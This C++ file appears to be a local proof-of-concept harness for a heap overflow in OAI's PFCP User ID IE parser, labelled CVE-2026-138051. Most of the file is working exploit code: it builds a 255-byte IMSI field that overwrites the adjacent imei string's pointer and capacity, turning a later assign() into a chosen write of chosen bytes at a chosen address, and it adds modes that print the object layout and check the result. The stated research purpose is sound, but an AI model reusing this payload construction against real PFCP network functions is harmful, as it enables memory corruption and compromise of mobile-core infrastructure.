/* Pointer-slot experiment for CVE-2026-138051 (OAI PFCP User ID IE).
 * Uses the SAME byte-exact vendor slices as the staged harness. Harness-only
 * scaffolding; no network, no live service, no external system.
 *
 * Modes:
 *   layout : print exact object/member offsets and harness target addresses.
 *   ww     : overflow the IMSI read over imei's std::string pointer/capacity
 *            slots, set imsif|imeif so imei.assign() runs afterwards, and
 *            observe chosen bytes landing at chosen target A.
 *   ww-b   : same, target B with different marker bytes (address/byte control).
 *   safe   : length 8, same flags and marker: target must stay zero.
 * The fixed-slice binary runs `ww` with the harness-local one-line guard.
 */
#include "../harness/prelude.h"

#include "slices/imsi-vuln.inc"
#include "slices/msisdn-vuln.inc"

#include "../harness/scaffold.h"

namespace pfcp {
#include "slices/user-id-active.inc"
}

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <unistd.h>
#include <sys/socket.h>
#include <streambuf>

using IE = pfcp::pfcp_user_id_ie;

/* Minimal socket-backed streambuf: feeds the exact wire bytes through a
 * loopback AF_UNIX socketpair into the vendor's std::istream-based loader. */
class fd_streambuf : public std::streambuf {
  int fd;
  char gbuf[64];

 protected:
  std::streamsize xsgetn(char* s, std::streamsize n) override {
    std::streamsize got = 0;
    while (got < n) {
      ssize_t r = ::read(fd, s + got, (size_t)(n - got));
      if (r <= 0) break;
      got += r;
    }
    return got;
  }
  int_type underflow() override {
    ssize_t r = ::read(fd, gbuf, sizeof(gbuf));
    if (r <= 0) return traits_type::eof();
    setg(gbuf, gbuf, gbuf + r);
    return traits_type::to_int_type(*gptr());
  }

 public:
  explicit fd_streambuf(int f) : fd(f) {}
};

static unsigned char g_target_a[64];
static unsigned char g_target_b[64];

static size_t off(const void* base, const void* member) {
  return (const char*)member - (const char*)base;
}

static void layout() {
  IE* ie = new IE();
  const char* base = (const char*)ie;
  printf("SIZEOF %zu\n", sizeof(IE));
  printf("OFF_u1b %zu\n", off(base, &ie->u1.b));
  printf("OFF_len_imsi %zu\n", off(base, &ie->length_of_imsi));
  printf("OFF_imsi_b %zu\n", off(base, &ie->imsi.u1.b[0]));
  printf("OFF_imsi_num_digits %zu\n", off(base, &ie->imsi.num_digits));
  printf("OFF_len_imei %zu\n", off(base, &ie->length_of_imei));
  printf("OFF_imei %zu\n", off(base, &ie->imei));
  printf("OFF_imei_size %zu\n", off(base, (const char*)&ie->imei + 8));
  printf("OFF_imei_cap %zu\n", off(base, (const char*)&ie->imei + 16));
  printf("OFF_len_msisdn %zu\n", off(base, &ie->length_of_msisdn));
  printf("OFF_msisdn_b %zu\n", off(base, &ie->msisdn.u1.b[0]));
  printf("OFF_len_nai %zu\n", off(base, &ie->length_of_nai));
  printf("OFF_nai %zu\n", off(base, &ie->nai));
  printf("TARGET_A %p\n", (void*)&g_target_a[0]);
  printf("TARGET_B %p\n", (void*)&g_target_b[0]);
  printf("LAYOUT_DONE\n");
}

static void dump(const char* label, unsigned char* t) {
  printf("%s:", label);
  for (size_t i = 0; i < 16; ++i) printf(" %02x", t[i]);
  printf("\n");
}

static int write_where(const char* mode, bool raw) {
  bool second = !strcmp(mode, "ww-b");
  bool safe = !strcmp(mode, "safe");
  bool loop = !strcmp(mode, "loop");
  unsigned char* target = second ? g_target_b : g_target_a;
  const char* marker = second ? "01234567" : "ABCDEFGH";

  memset(g_target_a, 0, sizeof(g_target_a));
  memset(g_target_b, 0, sizeof(g_target_b));
  IE* ie = new IE(); /* leaked: no destructor on the fake string */
  size_t b = off((const char*)ie, &ie->imsi.u1.b[0]);
  size_t p = off((const char*)ie, (const char*)&ie->imei);
  size_t cap = off((const char*)ie, (const char*)&ie->imei + 16);
  printf("WW mode=%s off_imsi=%zu off_imei_ptr=%zu off_imei_cap=%zu target=%p marker=%s\n",
         mode, b, p, cap, (void*)target, marker);

  /* 255 chosen bytes at object offsets b .. b+254. */
  std::string body;
  body.reserve(255);
  for (unsigned i = 0; i < 255; ++i) body.push_back((char)0x5a);
  if (!safe) {
    /* Place chosen pointer and capacity words at their body byte indices. */
    uint64_t tgt = (uint64_t)(uintptr_t)target;
    size_t pi = p - b;
    if (pi + 8 > 255 || (cap - b) + 8 > 255) {
      printf("WW_UNREACHABLE pi=%zu capi=%zu\n", pi, cap - b);
      return 3;
    }
    for (int k = 0; k < 8; ++k)
      body[pi + k] = (char)((tgt >> (8 * k)) & 0xff);
    /* capacity 0x1000: even (long-string), large enough to skip realloc. */
    for (int k = 0; k < 8; ++k)
      body[(cap - b) + k] = (char)(k == 0 ? 0x00 : (k == 1 ? 0x10 : 0x00));
  }

  std::string wire;
  wire.push_back((char)0x03);       /* u1.b: imsif=1, imeif=1 */
  wire.push_back((char)(safe ? 8 : 255)); /* length_of_imsi */
  wire += safe ? body.substr(0, 8) : body;
  wire.push_back((char)8);          /* length_of_imei */
  wire += marker;                   /* e[8]; assign() should copy these */

  int sv[2] = {-1, -1};
  fd_streambuf* sb = nullptr;
  if (loop) {
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) return 4;
    ssize_t n = ::write(sv[1], wire.data(), wire.size());
    if (n != (ssize_t)wire.size()) return 5;
    ::close(sv[1]);
    sb = new fd_streambuf(sv[0]);
  }
  std::istringstream mem(wire);
  std::istream is(loop ? static_cast<std::streambuf*>(sb) : mem.rdbuf());
  ie->load_from(is);
  if (loop) { ::close(sv[0]); delete sb; }
  printf("WW post len_imsi=%u imei.size=%zu imei.capacity=%zu\n",
         ie->length_of_imsi, ie->imei.size(), ie->imei.capacity());
  dump("WW target_a", g_target_a);
  dump("WW target_b", g_target_b);
  int chosen = 0;
  for (int i = 0; i < 8; ++i)
    if (target[i] == (unsigned char)marker[i]) chosen++;
  printf("WW_CHOSEN count=%d/8 mode=%s\n", chosen, mode);
  printf("WW_DONE mode=%s\n", mode);
  if (raw) return 0;
  /* The deliberate 147-byte overflow smashes adjacent allocator metadata;
   * skip process teardown so the WW observation is not followed by an
   * unrelated abort. The raw teardown abort is recorded separately. */
  _exit(0);
}
int main(int argc, char** argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  if (argc < 2) { printf("usage: driver-ptr layout|ww|ww-b|safe|ww-raw\n"); return 2; }
  if (!strcmp(argv[1], "layout")) { layout(); return 0; }
  /* ww-raw returns normally so the allocator teardown abort is recorded. */
  return write_where(argv[1], !strcmp(argv[1], "ww-raw"));
}
